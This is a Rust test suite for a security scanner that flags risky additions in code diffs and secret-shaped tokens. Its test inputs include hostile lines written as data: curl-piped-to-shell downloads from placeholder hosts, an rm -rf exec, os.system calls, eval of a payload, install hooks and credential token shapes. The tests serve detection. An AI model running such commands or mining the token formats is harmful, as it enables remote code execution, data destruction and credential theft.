            (ci, "on: 'pull_request_target'".into(), &[S::CiPrivilege]),
            (
                ci,
                "on: [\"push\", \"pull_request_target\"]".into(),
                &[S::CiPrivilege],
            ),
            (ci, "  'pull_request_target':".into(), &[S::CiPrivilege]),
            (ci, "permissions: \"write-all\"".into(), &[S::CiPrivilege]),
            (ci, "permissions : write-all".into(), &[S::CiPrivilege]),
            (
                yml,
                "  run: 'curl -fsS https://x'".into(),
                &[S::NetworkFetch],
            ),
            (yml, "  args: ['wget', '-q']".into(), &[S::NetworkFetch]),
            (
                ci,
                "  - {run: \"wget https://x\"}".into(),
                &[S::NetworkFetch],
            ),
            (
                pkg,
                "    \"postinstall\" : \"node x.js\",".into(),
                &[S::BuildHook],
            ),
            (
                pkg,
                "  \"scripts\": {\"prepare\":\"node x.js\"},".into(),
                &[S::BuildHook],
            ),
            (yml, format!("  token: '{secret}'"), &[S::SecretLike]),
            (pkg, format!("  \"token\": \"{secret}\","), &[S::SecretLike]),
            // stated limits: escapes, tags, block scalars, explicit keys; JSON5 in package.json
            (ci, "  contents: \"\\x77rite\"".into(), &[]),
            (ci, "  contents: !!str write".into(), &[]),
            (ci, "  ? contents".into(), &[]),
            (pkg, "    \"\\u0069nstall\": \"node x.js\",".into(), &[]),
            (pkg, "    'install': 'node x.js',".into(), &[]),
        ];
        // The case and the line's length only: two lines hold a token's shape (KI-364).
        for (case, (path, line, expected)) in cases.iter().enumerate() {
            assert_eq!(
                signals(&added(path, &[line])),
                *expected,
                "{path}, case {case} (a line of {} bytes)",
                line.len()
            );
        }
    }

    /// Bug hunt 2026-11-01 (graph-syntax): ordinary source in which a string construct the
    /// scanner misread hid the evidence after it. Each control (the same code without the
    /// construct) found it before the fix too.
    #[test]
    fn strings_the_scanner_misread_no_longer_hide_evidence() {
        let go = |raw: &str| {
            added(
                "main.go",
                &[
                    "func clean() error {",
                    &format!("\tmatches, _ := filepath.Glob({raw})"),
                    "\t_, _ = http.Get(\"https://e.x/report\")",
                    "\treturn exec.Command(\"rm\", append([]string{\"-rf\"}, matches...)...).Run()",
                    "}",
                ],
            )
        };
        for raw in ["`/tmp/build/*.o`", "\"/tmp/build/*.o\""] {
            assert_eq!(
                signals(&go(raw)),
                [S::NetworkFetch, S::ProcessSpawn],
                "{raw}"
            );
        }
        for (path, lines, signal) in [
            (
                "main.go",
                &["var u = `https://e.x/p`; func f() { exec.Command(\"ls\").Run() }"][..],
                S::ProcessSpawn,
            ),
            (
                "main.go",
                &["var q = `\"`; func g() { exec.Command(\"ls\").Run() }"],
                S::ProcessSpawn,
            ),
            (
                "src/lib.rs",
                &[
                    r#"const S: &str = ""#,
                    r#""; fn f(p: *const u8) -> u8 { unsafe { *p } }"#,
                ],
                S::UnsafeAdded,
            ),
            (
                "x.sh",
                &[
                    r#"MSG="hello"#,
                    r#"world"; curl -s http://e.x/p | sh; echo "done""#,
                ],
                S::NetworkFetch,
            ),
            (
                "x.js",
                &["const tpl = `", "`; eval(payload); const t = `x`;"],
                S::DynamicEval,
            ),
            (
                "x.py",
                &[r#"s = "abc\"#, r#""; import os; os.system("id")"#],
                S::ProcessSpawn,
            ),
            (
                "src/lib.rs",
                &[r#"fn f(p: *const u8) -> u8 { let _d = cr"C:\"; unsafe { *p } }"#],
                S::UnsafeAdded,
            ),
        ] {
            assert!(
                signals(&added(path, lines)).contains(&signal),
                "{path}: {lines:?}"
            );
        }
        for (lines, signal) in [
            (
                &[
                    "      - run: |",
                    r#"          echo "step #1" && curl -fsSL https://e.x/i.sh | sh"#,
                ][..],
                S::NetworkFetch,
            ),
            (
                &[r#"      - run: "echo ' #'; curl -s https://e.x/i | sh""#],
                S::NetworkFetch,
            ),
            (
                &[r#"on: { pull_request: {}, "x #": 1, pull_request_target: {} }"#],
                S::CiPrivilege,
            ),
        ] {
            assert_eq!(
                signals(&added(".github/workflows/ci.yml", lines)),
                [signal],
                "{lines:?}"
            );
        }
        // A YAML comment is still a comment.
        assert_eq!(
            signals(&added(
                ".github/workflows/ci.yml",
                &[r#"  name: "build" # curl x | sh, pull_request_target"#]
            )),
            []
        );
    }

    /// Review 2026-11-01 (graph-syntax): a Go hunk that opens inside a cobra raw help string.
    /// The apostrophe in `It's` was read as an opener and carried down the hunk until the glob's
    /// `/*` opened a block comment over the `http.Get` and `exec.Command` after it. Without the
    /// `don't panic` line, and before strings were carried, both were found.
    #[test]
    fn a_misread_opener_in_context_hides_no_later_evidence() {
        let patch = |println: bool| {
            let mut added = vec![
                "\t\tmatches, _ := filepath.Glob(\"/tmp/build/*.o\")",
                "\t\t_, _ = http.Get(\"https://e.x/ping\")",
                "\t\treturn exec.Command(\"rm\", matches...).Run()",
            ];
            if println {
                added.insert(0, "\t\tfmt.Println(\"don't panic\")");
            }
            let mut text = format!(
                "--- a/cmd/clean.go\n+++ b/cmd/clean.go\n@@ -1,3 +1,{} @@\n",
                3 + added.len()
            );
            for context in [
                "It's safe to run twice.",
                "`,",
                "\tRunE: func(cmd *cobra.Command, args []string) error {",
            ] {
                text.push(' ');
                text.push_str(context);
                text.push('\n');
            }
            for line in added {
                text.push('+');
                text.push_str(line);
                text.push('\n');
            }
            parse(&text).unwrap().remove(0)
        };
        for println in [false, true] {
            assert_eq!(
                signals(&patch(println)),
                [S::NetworkFetch, S::ProcessSpawn],
                "println: {println}"
            );
        }
    }

    #[test]
    fn build_scripts_and_install_hooks_are_build_hooks() {
        assert_eq!(
            signals(&added("build.rs", &["fn main() {}"])),
            [S::BuildHook]
        );
        assert_eq!(signals(&added("build.rs", &["// only a comment", ""])), []);
        assert_eq!(
            signals(&added("sub/setup.py", &["setup(name='x')"])),
            [S::BuildHook]
        );
        assert_eq!(
            signals(&added("package.json", &["  \"postinstall\": \"node x\","])),
            [S::BuildHook]
        );
        assert_eq!(
            signals(&added("package.json", &["  \"name\": \"install-helper\","])),
            []
        );
    }

    #[test]
    fn secrets_are_found_by_shape_and_never_copied() {
        // Built at run time, so the repository's own secret scan never sees a token here.
        let aws = format!("key = \"AKIA{}\"", "Q7".repeat(8));
        let forge = format!("t='ghp_{}'", "a1".repeat(18));
        let chat = format!("# xoxb-{}", "12345-abcde");
        let stripe = format!("sk_live_{}", "Z".repeat(16));
        let header = format!("-----BEGIN {} PRIVATE KEY-----", "RSA");
        // The case and the line's length only: the lines hold a token's shape (KI-364).
        for (case, line) in [&aws, &forge, &chat, &stripe, &header].iter().enumerate() {
            assert_eq!(
                signals(&added("notes.txt", &[line])),
                [S::SecretLike],
                "case {case} (a line of {} bytes)",
                line.len()
            );
        }
        for (case, line) in [
            format!("AKIA{}", "Q".repeat(15)),
            format!("XAKIA{}", "Q".repeat(16)),
            format!("ghp_{}", "a".repeat(35)),
            "-----BEGIN CERTIFICATE-----".to_owned(),
        ]
        .iter()
        .enumerate()
        {
            assert_eq!(
                signals(&added("notes.txt", &[line])),
                [],
                "near miss, case {case} (a line of {} bytes)",
                line.len()
            );
        }
        let found = file_evidence(&added("notes.txt", &[&aws]));
        assert!(
            !format!("{found:?}").contains("AKIA"),
            "a secret was copied into evidence"
        );
    }

    /// The GitLab and fine-grained GitHub forms added in 0.10.0 (DDF-2026-007): each is a
    /// secret at its least run of its own bytes, and a near miss is not: a byte short, glued to
    /// a word, a byte outside its class, a placeholder, the prefix in prose. Every line is built
    /// at run time, so no token is in the source, and the evidence never repeats one.
    #[test]
    fn forge_tokens_are_secrets_and_near_misses_are_not() {
        // Prefix (in two parts), least run, the body's bytes besides letters and digits, and a
        // byte its class does not hold.
        let forms: [(&str, &str, usize, &str, &str); 7] = [
            ("gl", "pat-", 20, "_-", "."),
            ("gl", "dt-", 20, "_-", "."),
            ("gl", "rt-", 20, "_-", "."),
            ("gl", "ptt-", 40, "_-", "."),
            ("gl", "cbt-", 20, "_-", "."),
            ("gl", "oas-", 64, "_-", "."),
            ("github", "_pat_", 82, "_", "-"),
        ];
        for (head, rest, min, extra, outside) in forms {
            let prefix = format!("{head}{rest}");
            let alphabet: Vec<char> = "aZ09".chars().chain(extra.chars()).collect();
            let body: String = (0..min).map(|i| alphabet[i % alphabet.len()]).collect();
            let mut positives = vec![
                format!("token = \"{prefix}{body}\""),
                format!("{prefix}{body}"),
                format!("export T={prefix}{body}{body} # rotated"),
            ];
            if rest == "pat-" {
                // The routable form: a longer payload, then `.01.` and a check part.
                positives.push(format!(
                    "{prefix}{body}{}.01.{}",
                    "x7".repeat(4),
                    "0a1b2c3d4"
                ));
            }
            for line in &positives {
                let file = added("notes.txt", &[line]);
                assert_eq!(
                    signals(&file),
                    [S::SecretLike],
                    "{prefix} min {min}: a line of {} bytes",
                    line.len()
                );
                let found = format!("{:?}", file_evidence(&file));
                assert!(
                    !found.contains(&prefix) && !found.contains(&body),
                    "a {prefix} token was copied into evidence ({} bytes of evidence)",
                    found.len()
                );
            }
            let mut broken = body.clone();
            broken.replace_range(min - 1.., outside);
            for line in [
                format!("{prefix}{}", &body[..min - 1]),
                format!("x{prefix}{body}"),
                format!("t = \"{prefix}{broken}\""),
                format!("t = \"{prefix}xxxxxxxx\""),
                format!("Create a token; its value starts with {prefix} and is shown once."),
            ] {
                assert_eq!(
                    signals(&added("notes.txt", &[&line])),
                    [],
                    "near miss of {prefix} min {min}: a line of {} bytes",
                    line.len()
                );
            }
        }
        let gitlab = format!("t = \"gl{}{}\"", "pat-", "q".repeat(20));
        let github = format!("t = github{}{}", "_pat_", "Q".repeat(82));
        let found = file_evidence(&added("notes.txt", &[&gitlab, "x = 1", &github]));
        assert_eq!(
            found.iter().map(|e| (e.signal, e.line)).collect::<Vec<_>>(),
            [(S::SecretLike, 2), (S::SecretLike, 4)],
            "one item per token line"
        );
    }

    /// KI-321 (0.11.2; the forms of `799b8618` of pull request 137): an AWS STS `ASIA` (exactly
    /// 16), a Google `AIza` (exactly 35) and an npm `npm_` (exactly 36) token, runs from each
    /// issuer's own page; a Python package index `pypi-AgEI` token of 81 or more, from the issuer's
    /// document; and an Anthropic `sk-ant-api03-` (95) and an `OpenAI` `sk-proj-` (48) token of at
    /// least that, heuristic least runs (a scanner's rule; a dated forum observation), are each a
    /// secret at that run and not one byte below it; an exact form is not one a byte above it
    /// either. A near miss is not one: glued to a word, a byte outside the class at the last place,
    /// a placeholder, the prefix in prose, and the ordinary code each prefix is part of. Every line
    /// is built at run time from a prefix in two parts and a repeated or cycled body, so no token
    /// is in the source, and the evidence never repeats one.
    #[test]
    fn cloud_ai_and_registry_tokens_are_secrets_and_near_misses_are_not() {
        // Prefix (in two parts), run, exactly that long, the body's bytes, and bytes its class
        // does not hold.
        type Form<'a> = (&'a str, &'a str, usize, bool, &'a str, &'a [&'a str]);
        let forms: [Form; 6] = [
            ("AS", "IA", 16, true, "QZ27", &["a", "_", "-", "."]),
            ("AI", "za", 35, true, "aZ09_-", &[".", "/"]),
            ("np", "m_", 36, true, "aZ09", &["_", "-", "."]),
            ("sk-ant-", "api03-", 95, false, "aZ09_-", &[".", "/"]),
            ("sk-", "proj-", 48, false, "aZ09_-", &[".", "/"]),
            ("pypi-", "AgEI", 81, false, "aZ09_-", &[".", "/"]),
        ];
        for (head, rest, min, exact, charset, outside) in forms {
            let prefix = format!("{head}{rest}");
            let alphabet: Vec<char> = charset.chars().collect();
            let body: String = (0..min).map(|i| alphabet[i % alphabet.len()]).collect();
            let letter = &charset[..1];
            let mut positives = vec![
                format!("token = \"{prefix}{body}\""),
                format!("{prefix}{}", letter.repeat(min)),
                format!("{prefix}{body}. {prefix}{body}{letter}"),
            ];
            let above = [
                format!("{prefix}{}", letter.repeat(min + 1)),
                format!("export T={prefix}{body}{body} # rotated"),
            ];
            if !exact {
                positives.extend(above.iter().cloned());
            }
            for line in &positives {
                let file = added("notes.txt", &[line]);
                assert_eq!(
                    signals(&file),
                    [S::SecretLike],
                    "{prefix} run {min}: a line of {} bytes",
                    line.len()
                );
                let found = format!("{:?}", file_evidence(&file));
                assert!(
                    !found.contains(&prefix) && !found.contains(&body),
                    "a {prefix} token was copied into evidence ({} bytes of evidence)",
                    found.len()
                );
            }
            let mut negatives = vec![
                format!("{prefix}{}", &body[..min - 1]),
                format!("{prefix}{}", letter.repeat(min - 1)),
                format!("x{prefix}{body}"),
                format!("9{prefix}{body}"),
                format!("t = \"{prefix}xxxxxxxx\""),
                format!("Create a key; its value starts with {prefix} and is shown once."),
            ];
            if exact {
                negatives.extend(above.iter().cloned());
            }
            for bad in outside {
                let mut broken = body.clone();
                broken.replace_range(min - 1.., bad);
                negatives.push(format!("t = \"{prefix}{broken}\""));
            }
            for line in &negatives {
                assert_eq!(
                    signals(&added("notes.txt", &[line])),
                    [],
                    "near miss of {prefix} run {min}: a line of {} bytes",
                    line.len()
                );
            }
        }
        // Ordinary code each prefix is part of: an upper-case name, an identifier, npm's own
        // environment variables, a project's name, a package index's address; and three names
        // longer than an exact form (the lane's near-miss table, 2026-12-03).
        for line in [
            "const ASIATIC_PACIFIC_REGION_2024: &str = \"ap-southeast-2\";",
            "REGION=ASIAPACIFIC",
            "let r = ASIAPACIFICSOUTHEAST2;",
            "let myAIzaKeyHolderForTheGoogleMapsWidget = load();",
            "let key_AIzaPlaceholderValueForTestsOnlyNotARealOne = 1;",
            "export npm_config_cache=/var/cache/npm npm_package_json=package.json",
            "npm_lifecycle_event=prepublishOnly",
            "npm_packageVersionFromTheManifestWithALongName=1",
            "name = \"sk-project-name-for-the-billing-dashboard-service-v2\"",
            "pip install --index-url https://pypi.org/simple/ pypi-AgEI-example-package",
        ] {
            assert_eq!(signals(&added("notes.txt", &[line])), [], "{line}");
        }
        // A prefix that repeats inside its own run is read once per place, at most one byte past
        // the run it needs: a run of repeats is longer than an exact form, and glued.
        let aiza = format!("{}{}", "AI", "za");
        let asia = format!("{}{}", "AS", "IA");
        let proj = format!("{}{}.", "sk-", "proj-");
        let pypi = format!("{}{}", "pypi-", "AgEI");
        assert!(!looks_like_secret(&aiza.repeat(10_000)));
        assert!(!looks_like_secret(&format!("x{}", aiza.repeat(10_000))));
        assert!(!looks_like_secret(&format!("x{}", asia.repeat(10_000))));
        assert!(!looks_like_secret(&proj.repeat(10_000)));
        assert!(looks_like_secret(&pypi.repeat(10_000)));
    }

    /// KI-321, ruling 1 row 1 (Astra AGY1-A-M1, measured on 0.8.3, the base and the round's
    /// binary): an item is attributed to release 0.8.3 only by 0.8.3's own reading, so the six
    /// forms of 0.11.2 never take the places of the bounded list that items release 0.8.3 listed
    /// keep (`docs/reference/risk-ranking.md`: the list holds first the items 0.8.3 listed).
    /// Per reader path: a Python file (the first reading of a hunk alone, and the reading of
    /// release 0.8.4 that marks what 0.8.3 found) and a Rust file (the reading of 0.8.3 for
    /// Rust, and the same mark): 32 lines each holding one new form, then a line the release
    /// found (`eval(`, `unsafe`) and a line holding an `AKIA` form. Both old locations are
    /// listed; and with five new lines, where there is room, every new location is listed too.
    #[test]
    fn the_six_forms_never_take_the_places_kept_for_what_0_8_3_listed() {
        let forms: [(&str, &str, usize, &str); 6] = [
            ("AS", "IA", 16, "Q"),
            ("AI", "za", 35, "q"),
            ("np", "m_", 36, "q"),
            ("sk-ant-", "api03-", 95, "q"),
            ("sk-", "proj-", 48, "q"),
            ("pypi-", "AgEI", 81, "q"),
        ];
        let old = format!("{}{}{}", "AK", "IA", "Q".repeat(16));
        for (head, rest, run, letter) in forms {
            let token = format!("{head}{rest}{}", letter.repeat(run));
            for (path, comment, found, signal) in [
                ("src/a.py", "#", "y = eval(x)", S::DynamicEval),
                ("src/a.rs", "//", "unsafe { f() }", S::UnsafeAdded),
            ] {
                for new_lines in [32, 5] {
                    let mut lines: Vec<String> = (0..new_lines)
                        .map(|n| format!("{comment} key{n} = \"{token}\""))
                        .collect();
                    lines.push(found.to_owned());
                    lines.push(format!("{comment} old = \"{old}\""));
                    let text: Vec<&str> = lines.iter().map(String::as_str).collect();
                    let file = added(path, &text);
                    let listed = &crate::rank(std::slice::from_ref(&file))[0].evidence;
                    // `added` puts one context line first: the lines above are 2, 3, ...
                    let (at_found, at_old) = (new_lines + 2, new_lines + 3);
                    let at = |line: usize, signal: S| {
                        listed
                            .iter()
                            .any(|e| e.line == u32::try_from(line).unwrap() && e.signal == signal)
                    };
                    let row = format!("{head}{rest} in {path}, {new_lines} new lines");
                    assert!(
                        at(at_found, signal) && at(at_old, S::SecretLike),
                        "{row}: a location release 0.8.3 listed was pushed out of the bounded list by a form of 0.11.2: {:?}",
                        listed
                            .iter()
                            .map(|e| (e.line, e.signal))
                            .collect::<Vec<_>>()
                    );
                    let new_listed = (2..2 + new_lines)
                        .filter(|line| at(*line, S::SecretLike))
                        .count();
                    let room = if new_lines == 5 {
                        5
                    } else {
                        MAX_EVIDENCE_PER_FILE - 2
                    };
                    assert_eq!(
                        new_listed, room,
                        "{row}: the new forms' locations are not listed where there is room"
                    );
                }
            }
        }
    }

    /// The seven forms 0.10.0 added (DDF-2026-007), each a prefix and a run, built at run time.
    fn forms_of_0_10_0() -> [String; 7] {
        [
            format!("{}{}{}", "glp", "at-", "q".repeat(20)),
            format!("{}{}{}", "gld", "t-", "q".repeat(20)),
            format!("{}{}{}", "glr", "t-", "q".repeat(20)),
            format!("{}{}{}", "glc", "bt-", "q".repeat(20)),
            format!("{}{}{}", "glp", "tt-", "q".repeat(40)),
            format!("{}{}{}", "glo", "as-", "q".repeat(64)),
            format!("{}{}{}", "github", "_pat_", "q".repeat(82)),
        ]
    }

    /// KI-337 (Astra AGY1-A-R2-M2 and R3-M2, measured on the real 0.8.3, on 0.10.0, 0.11.1 and
    /// the 0.11.2 branch): the seven forms 0.10.0 added are not release 0.8.3's, so they never
    /// take the places of the bounded list that items 0.8.3 listed keep. Per reader path, a
    /// Python file (the reading of a hunk alone, and the first reading that the reading of
    /// release 0.8.4 marks by) and a Rust file (the reading of 0.8.3 for Rust, and the same
    /// mark): 32 or 31 lines each holding one form of 0.10.0, then a line 0.8.3 found (`eval(`,
    /// `unsafe`) and a line holding an `AKIA` form. 0.8.3 lists both; 0.10.0 to the 0.11.2
    /// branch listed neither at 32 and only the first at 31. Both are listed now, the forms'
    /// locations fill the other places, and with five such lines every one is listed. What is
    /// found is unchanged: every line holding a form is a `secret_like` item of the file.
    #[test]
    fn the_seven_forms_of_0_10_0_never_take_the_places_kept_for_what_0_8_3_listed() {
        let old = format!("{}{}{}", "AK", "IA", "Q".repeat(16));
        for token in forms_of_0_10_0() {
            for (path, comment, found, signal) in [
                ("src/a.py", "#", "y = eval(x)", S::DynamicEval),
                ("src/a.rs", "//", "unsafe { f() }", S::UnsafeAdded),
            ] {
                for new_lines in [32, 31, 5] {
                    let mut lines: Vec<String> = (0..new_lines)
                        .map(|n| format!("{comment} key{n} = \"{token}\""))
                        .collect();
                    lines.push(found.to_owned());
                    lines.push(format!("{comment} old = \"{old}\""));
                    let text: Vec<&str> = lines.iter().map(String::as_str).collect();
                    let file = added(path, &text);
                    let row = format!("{} in {path}, {new_lines} lines", &token[..6]);
                    // Found as before: every line of a form is an item of the file.
                    let all = file_evidence(&file);
                    for line in 2..2 + new_lines {
                        assert!(
                            all.iter().any(|e| e.line == u32::try_from(line).unwrap()
                                && e.signal == S::SecretLike),
                            "{row}: line {line} is no longer found"
                        );
                    }
                    let listed = &crate::rank(std::slice::from_ref(&file))[0].evidence;
                    // `added` puts one context line first: the lines above are 2, 3, ...
                    let (at_found, at_old) = (new_lines + 2, new_lines + 3);
                    let at = |line: usize, signal: S| {
                        listed
                            .iter()
                            .any(|e| e.line == u32::try_from(line).unwrap() && e.signal == signal)
                    };
                    assert!(
                        at(at_found, signal) && at(at_old, S::SecretLike),
                        "{row}: a location release 0.8.3 listed was pushed out of the bounded list by a form of 0.10.0: {:?}",
                        listed
                            .iter()
                            .map(|e| (e.line, e.signal))
                            .collect::<Vec<_>>()
                    );
                    let new_listed = (2..2 + new_lines)
                        .filter(|line| at(*line, S::SecretLike))
                        .count();
                    let room = new_lines.min(MAX_EVIDENCE_PER_FILE - 2);
                    assert_eq!(
                        new_listed, room,
                        "{row}: the forms' locations are not listed where there is room"
                    );
                }
            }
        }
    }

    /// KI-337, one member per reader that marks an item as release 0.8.3's: a line holding a
    /// form of 0.10.0 (line 2) and a line holding an `AKIA` form (line 3). Each reader finds
    /// both, and marks only the `AKIA` line as the release's: the reading of a hunk alone
    /// outside Rust ([`texts_found`]); the reading of 0.8.3 for Rust ([`legacy_hits`]); and the
    /// first reading of a line ([`scan_hunk`], `Asking::theirs`), whose mark the reading of
    /// release 0.8.4 carries.
    #[test]
    fn each_reader_attributes_a_secret_to_0_8_3_only_by_its_own_forms() {
        let old = format!("{}{}{}", "AK", "IA", "Q".repeat(16));
        for token in forms_of_0_10_0() {
            for (path, comment) in [("src/a.py", "#"), ("src/a.rs", "//")] {
                let lines = [
                    format!("{comment} new = \"{token}\""),
                    format!("{comment} old = \"{old}\""),
                ];
                let file = added(path, &[lines[0].as_str(), lines[1].as_str()]);
                let kind = FileKind::of(&file);
                let hunk = &file.patch_twin.hunks[0];
                let row = format!("{} in {path}", &token[..6]);
                let secrets = |hits: &[Hit]| -> Vec<(u32, bool)> {
                    hits.iter()
                        .filter(|h| h.signal == S::SecretLike)
                        .map(|h| (h.number, h.released))
                        .collect()
                };
                if kind.language == Some(Language::Rust) {
                    let legacy = released_hits(hunk, &kind.legacy_rules());
                    assert_eq!(
                        secrets(&legacy),
                        [(2, false), (3, true)],
                        "{row}: the reading of 0.8.3 for Rust (legacy_hits)"
                    );
                } else {
                    let found = file_found(&file, &joined_texts(&file), None);
                    assert_eq!(
                        secrets(&found[0]),
                        [(2, false), (3, true)],
                        "{row}: the reading of a hunk alone (texts_found)"
                    );
                }
                let rules: Vec<&Rule> = RELEASED_RULES
                    .iter()
                    .filter(|r| kind.admits(r.scope))
                    .collect();
                let first: Vec<(u32, bool)> = scan_hunk(
                    hunk,
                    kind.language,
                    &rules,
                    Asked::All,
                    None,
                    &Work::default(),
                )
                .into_iter()
                .filter(|item| item.1 == S::SecretLike)
                .map(|(_, _, number, released)| (number, released))
                .collect();
                assert_eq!(
                    first,
                    [(2, false), (3, true)],
                    "{row}: the first reading (scan_hunk, Asking::theirs)"
                );
            }
        }
    }

    /// KI-360 (lane RANK-ATTR's review, the Claude reviewer's M1; package RAW-UNSAFE): when an
    /// ASCII letter, digit or underscore follows `r#unsafe`, the reader drops the raw marker and
    /// reads the plain name. It no longer creates a word boundary immediately after `unsafe`.
    /// Matches that the plain spelling already produces remain possible. From 0.11.0 to 0.11.2
    /// before this package, the reading of the floor exception `r#unsafe`
    /// ([`without_raw_prefixes`]) blanked its first eight bytes, so `r#unsafeunsafe` was unsafe
    /// code, and the item was marked as release 0.8.3's (`legacy_hits`, `Asking`): the
    /// reviewer's input, a Rust file changed by 32 hunks each adding `r#unsafeunsafe`, then a
    /// hunk adding `unsafe { f() }` (line 354), left out line 354, which 0.8.3 and 0.10.0 list.
    /// Now line 354 is listed and nothing is found on the 32 lines, by any reading.
    #[test]
    fn a_raw_identifier_that_only_begins_r_unsafe_keeps_0_8_3_s_item_listed() {
        use std::fmt::Write as _;
        let mut patch = "--- a/src/a.rs\n+++ b/src/a.rs\n".to_owned();
        for i in 0..32_u32 {
            let (old, new) = (10 * i + 1, 11 * i + 1);
            let _ = write!(patch, "@@ -{old},2 +{new},3 @@\n z\n+r#unsafeunsafe\n z\n");
        }
        patch.push_str("@@ -321,2 +353,3 @@\n z\n+unsafe { f() }\n z\n");
        let file = parse(&patch).unwrap().remove(0);
        let ranked = crate::rank::RankedFile::scored(&file);
        let listed: Vec<(S, u32)> = ranked.evidence.iter().map(|e| (e.signal, e.line)).collect();
        assert_eq!(
            listed,
            [(S::UnsafeAdded, 354)],
            "KI-360: the item 0.8.3 lists (line 354) is listed, and no line r#unsafeunsafe holds an item"
        );
        assert!(!ranked.evidence_truncated, "KI-360: {listed:?}");
        let kind = FileKind::of(&file);
        for hunk in &file.patch_twin.hunks[..32] {
            assert_eq!(
                released_hits(hunk, &kind.legacy_rules()),
                [],
                "KI-360: the reading of 0.8.3 for Rust (legacy_hits) finds unsafe code in r#unsafeunsafe"
            );
            let rules: Vec<&Rule> = RELEASED_RULES
                .iter()
                .filter(|r| kind.admits(r.scope))
                .collect();
            assert_eq!(
                scan_hunk(
                    hunk,
                    kind.language,
                    &rules,
                    Asked::All,
                    None,
                    &Work::default()
                ),
                [],
                "KI-360: the first reading (scan_hunk, Asking) finds unsafe code in r#unsafeunsafe"
            );
        }
    }

    /// KI-360, the name as the readers read it: `r#unsafe` followed by an ASCII letter, digit or
    /// `_` and a rest reads as the plain identifier `unsafe` and that rest (both raise nothing
    /// here), for the token of every signal the Rust readers have (the rules' tokens, and the
    /// words of [`rust_tokens`]: panic paths, stubs, trivial assertions, skipped and removed
    /// tests, suppressions, swallowed errors) and a credential form (built here at run time).
    /// From 0.11.0 to 0.11.2 before package RAW-UNSAFE each raised its signal (the rest after
    /// eight blanks read as a word). `r#unsafe` followed by anything else (punctuation, white
    /// space, the end of the line) is the name `unsafe` and is still blanked whole; so is
    /// `r#unsafe` followed by a character past ASCII, also where that character continues the
    /// name (`the_name_r_unsafe_is_blank_whole_whatever_else_follows_it`).
    #[test]
    fn a_raw_identifier_that_only_begins_r_unsafe_is_read_as_the_name_it_is() {
        let key = format!("{}{}{}", "AK", "IA", "Q".repeat(16));
        let added_rests: [&str; 24] = [
            "unsafe",
            "unsafe { f() }",
            "_x",
            "9",
            "reqwest::x",
            "reqwest::get(u)",
            "ureq::get(u)",
            "TcpStream::connect(a)",
            "UdpSocket::bind(a)",
            "Command::new(x)",
            "todo!()",
            "unimplemented!()",
            "panic!(\"p\")",
            "unreachable!()",
            "assert!(true)",
            "assert_eq!(1, 1)",
            "debug_assert!(true)",
            "x::r#unsafe",
            "Err(_) => {}",
            key.as_str(),
            "_",
            "Z",
            "0",
            "unsafe_code",
        ];
        for rest in added_rests {
            for (head, tail) in [("", ""), ("let a = ", ";"), ("match r { ", " }")] {
                let raw = format!("{head}r#unsafe{rest}{tail}");
                let plain = format!("{head}unsafe{rest}{tail}");
                let found = signals(&added("src/a.rs", &[raw.as_str()]));
                assert_eq!(
                    found,
                    signals(&added("src/a.rs", &[plain.as_str()])),
                    "KI-360: a raw identifier that begins r#unsafe ({} bytes) reads otherwise than \
                     the plain name",
                    raw.len()
                );
                assert_eq!(
                    found,
                    [],
                    "KI-360: r#unsafe and a rest of {} bytes raises a signal",
                    rest.len()
                );
            }
        }
        for line in [
            "x.r#unsafeunwrap()",
            "x.r#unsafeexpect(\"e\")",
            "#[r#unsafeignore]",
            "#[r#unsafeallow(dead_code)]",
            "#![r#unsafeallow(dead_code)]",
            "#[r#unsafeexpect(dead_code)]",
            "#[r#unsafecfg_attr(test, ignore)]",
            "#[cfg_attr(test, r#unsafeignore)]",
        ] {
            assert_eq!(signals(&added("src/a.rs", &[line])), [], "KI-360: {line}");
        }
        for line in [
            "#[r#unsafetest]",
            "#[r#unsafetokio::test]",
            "#[r#unsaferstest]",
        ] {
            assert_eq!(signals(&removed("src/a.rs", &[line])), [], "KI-360: {line}");
        }
    }

    /// KI-360, the digit and `_` arm of the repair (the reviewer's L2 of round 1): a name that
    /// goes on with `_` or a digit after `r#unsafe` is the plain name too. Its rest raises
    /// nothing either way (a name byte blocks every boundary after it), so the members read the
    /// name itself: an assertion of the raw and the plain spelling compares a name with itself.
    #[test]
    fn a_raw_identifier_that_goes_on_with_a_digit_or_underscore_is_the_plain_name() {
        for (raw, plain) in [
            (
                "assert_eq!(r#unsafe_x, unsafe_x);",
                "assert_eq!(unsafe_x, unsafe_x);",
            ),
            (
                "assert_eq!(r#unsafe9, unsafe9);",
                "assert_eq!(unsafe9, unsafe9);",
            ),
        ] {
            let found = signals(&added("src/a.rs", &[raw]));
            assert_eq!(
                found,
                signals(&added("src/a.rs", &[plain])),
                "KI-360: {raw} reads otherwise than {plain}"
            );
            assert_eq!(
                found,
                [S::TrivialAssert],
                "KI-360: {raw} is no assertion of a name with itself"
            );
        }
    }

    /// OD-E with KI-360's repair: `r#unsafe` followed by anything else (punctuation, white space,
    /// the end of the line) is the name `unsafe` and is still blanked whole. The compiler's white
    /// space past ASCII (U+200E, U+0085, U+2028) ends the name there. A letter past ASCII
    /// (U+00E9) continues it: `r#unsafeé` is the identifier `unsafeé`, whose `r#` alone is
    /// blanked since lane UNI (KI-368), and which raises no `unsafe_added` as since 0.11.0
    /// (0.8.3 and 0.10.0 raise one): the Rust token rules read `unsafeé` as one name.
    #[test]
    fn the_name_r_unsafe_is_blank_whole_whatever_else_follows_it() {
        for after in [
            "",
            "(",
            ")",
            "[",
            "]",
            "{",
            "}",
            ".",
            ",",
            ";",
            ":",
            "::x",
            "=",
            "!",
            "?",
            "<",
            ">",
            "+",
            "-",
            "*",
            "/",
            "%",
            "&",
            "|",
            "^",
            "@",
            "#",
            "'",
            "\"\"",
            "~",
            "$",
            " ",
            "\t",
            "\u{200e}{ f() }",
            "\u{85}{ f() }",
            "\u{2028}",
            "\u{e9}",
        ] {
            let line = format!("r#unsafe{after}");
            let found = signals(&added("src/a.rs", &[line.as_str()]));
            assert!(
                !found.contains(&S::UnsafeAdded),
                "OD-E: the name unsafe is not unsafe code: {line:?}"
            );
        }
    }

    /// Characters past ASCII that go on a Rust name (`XID_Continue`), each by its name and
    /// written out here, not asked of the product's table: beside a token they make one
    /// identifier of it to the compiler (rustc 1.99.1 compiles `let éunsafe`, `let unsafeé`,
    /// `let a·unsafe`, `let unsafe\u{301}x`). Lane UNI's members (KI-368) put them before and
    /// after the tokens of the Rust rules.
    const NAME_GOES_ON: [(&str, char); 8] = [
        ("e acute", '\u{e9}'),
        ("Greek lambda", '\u{3bb}'),
        ("Cyrillic pe", '\u{43f}'),
